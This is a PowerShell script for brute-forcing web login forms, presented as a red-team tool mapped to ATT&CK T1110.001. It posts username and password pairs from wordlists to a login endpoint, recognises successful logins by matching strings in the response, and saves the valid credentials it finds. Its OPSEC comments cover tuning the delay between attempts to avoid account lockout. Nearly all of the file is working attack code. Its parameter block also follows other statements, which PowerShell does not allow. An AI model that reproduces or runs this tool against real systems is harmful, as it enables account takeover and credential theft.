#Requires -Version 5.1
# ATT&CK: T1110.001 - Brute Force: Password Guessing
# OPSEC: Triggers 4104 (ScriptBlock logging). Each attempt generates a POST in target access logs.
#        Account lockout policies apply — use -DelayMs and -StopOnFirst to reduce exposure.
#        Response body is read in memory only; never written to disk unless -OutFile is specified.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][string]$Url,
    [Parameter(Mandatory)][string]$Wordlist,

    [string]$User        = "",
    [string]$UserFile    = "",
    [string]$Data        = "username=__USER__&password=__PASS__",
    [string]$SuccessStr  = "",
    [string]$FailStr     = "",

    [int]$TimeoutSec     = 5,
    [int]$DelayMs        = 0,
    [switch]$StopOnFirst,
    [string]$OutFile     = "",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    HTTP login brute forcer using native Invoke-WebRequest. No hydra or curl required.

.DESCRIPTION
    Submits POST requests to a login endpoint, substituting __USER__ and __PASS__ in the
    body template per attempt. Success detection is flexible: define what a valid response
    contains (-SuccessStr) or what a failed response always contains (-FailStr). Supports
    single user or a user list. Designed for authorized red team engagements only.

.PARAMETER Url
    Full URL of the login endpoint (e.g. http://10.10.10.10/login).

.PARAMETER Wordlist
    Path to password list, one entry per line.

.PARAMETER User
    Single username to attack.

.PARAMETER UserFile
    Path to username list (one per line). Mutually exclusive with -User.

.PARAMETER Data
    POST body template. Use __USER__ and __PASS__ as placeholders.
    Default: "username=__USER__&password=__PASS__"

.PARAMETER SuccessStr
    Declares a hit when the response body CONTAINS this string.

.PARAMETER FailStr
    Declares a hit when the response body does NOT contain this string.
    Use the error message shown on failed logins — more reliable than SuccessStr.

.PARAMETER TimeoutSec
    Per-request timeout in seconds. Default: 5.

.PARAMETER DelayMs
    Milliseconds to sleep between requests. Use to avoid account lockouts. Default: 0.

.PARAMETER StopOnFirst
    Stop after the first valid credential found (per user, then globally).

.PARAMETER OutFile
    Optional file path to save valid credentials (appended, not overwritten).

.PARAMETER Help
    Show this help message.

.EXAMPLE
    .\brute_login.ps1 -Url http://10.10.10.10/login -Wordlist .\pass.txt -User admin -SuccessStr "Welcome"
    .\brute_login.ps1 -Url http://10.10.10.10/login -Wordlist .\pass.txt -User admin -FailStr "Invalid credentials"
    .\brute_login.ps1 -Url http://corp.local/auth -Wordlist .\pass.txt -UserFile .\users.txt -FailStr "error" -DelayMs 500 -StopOnFirst
    .\brute_login.ps1 -Url http://10.10.10.10/login -Wordlist .\pass.txt -User admin@corp.com -Data "mail=__USER__&p=__PASS__" -FailStr "Incorrect"
#>

# Validate detection mode
if ($SuccessStr -eq "" -and $FailStr -eq "") {
    Write-Host "[-] Specify at least -SuccessStr or -FailStr for hit detection." -ForegroundColor Red
    exit 1
}

# Validate targeting
if ($User -eq "" -and $UserFile -eq "") {
    Write-Host "[-] Specify -User <username> or -UserFile <path>." -ForegroundColor Red
    exit 1
}

if (-not (Test-Path $Wordlist)) {
    Write-Host "[-] Wordlist not found: $Wordlist" -ForegroundColor Red
    exit 2
}

if ($UserFile -ne "" -and -not (Test-Path $UserFile)) {
    Write-Host "[-] User file not found: $UserFile" -ForegroundColor Red
    exit 2
}

function Test-Hit {
    param([string]$Body)
    if ($SuccessStr -ne "") { return $Body.Contains($SuccessStr) }
    return -not $Body.Contains($FailStr)
}

function Invoke-UserAttack {
    param([string]$TargetUser)

    $passwords = @(Get-Content $Wordlist)   # @() forces array — single-line files return string
    $total     = $passwords.Count
    Write-Host "[*] Attacking user: $TargetUser — $total passwords" -ForegroundColor Yellow

    for ($i = 0; $i -lt $passwords.Count; $i++) {
        $password = $passwords[$i]
        $pct      = [int](($i / $total) * 100)

        Write-Progress -Activity "Brute-forcing $TargetUser" `
                       -Status "$($i+1)/$total — $password" `
                       -PercentComplete $pct

        $body = $Data -replace '__USER__', $TargetUser -replace '__PASS__', $password

        try {
            $resp = Invoke-WebRequest -Uri $Url `
                                      -Method POST `
                                      -Body $body `
                                      -UseBasicParsing `
                                      -TimeoutSec $TimeoutSec `
                                      -ErrorAction Stop
            $content = $resp.Content
        } catch [System.Net.WebException] {
            # Capture body even on non-2xx — some apps return 401/403 with a body
            $errResp = $_.Exception.Response
            if ($errResp -ne $null) {
                $reader  = [System.IO.StreamReader]::new($errResp.GetResponseStream())
                $content = $reader.ReadToEnd()
                $reader.Close()
            } else {
                if ($DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }
                continue
            }
        } catch {
            if ($DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }
            continue
        }

        if (Test-Hit -Body $content) {
            Write-Progress -Activity "Brute-forcing $TargetUser" -Completed
            Write-Host "[+] VALID: $TargetUser : $password" -ForegroundColor Green
            if ($OutFile -ne "") {
                "$TargetUser : $password" | Out-File -FilePath $OutFile -Append -Encoding utf8
            }
            if ($StopOnFirst) { return $true }
        }

        if ($DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }
    }

    Write-Progress -Activity "Brute-forcing $TargetUser" -Completed
    return $false
}

# Main loop
$users = if ($User -ne "") { @($User) } else { @(Get-Content $UserFile) }

foreach ($u in $users) {
    $hit = Invoke-UserAttack -TargetUser $u
    if ($hit -and $StopOnFirst) { break }
}

Write-Host "[*] Done." -ForegroundColor Yellow
if ($OutFile -ne "") {
    Write-Host "[*] Valid credentials saved to $OutFile" -ForegroundColor Yellow
}
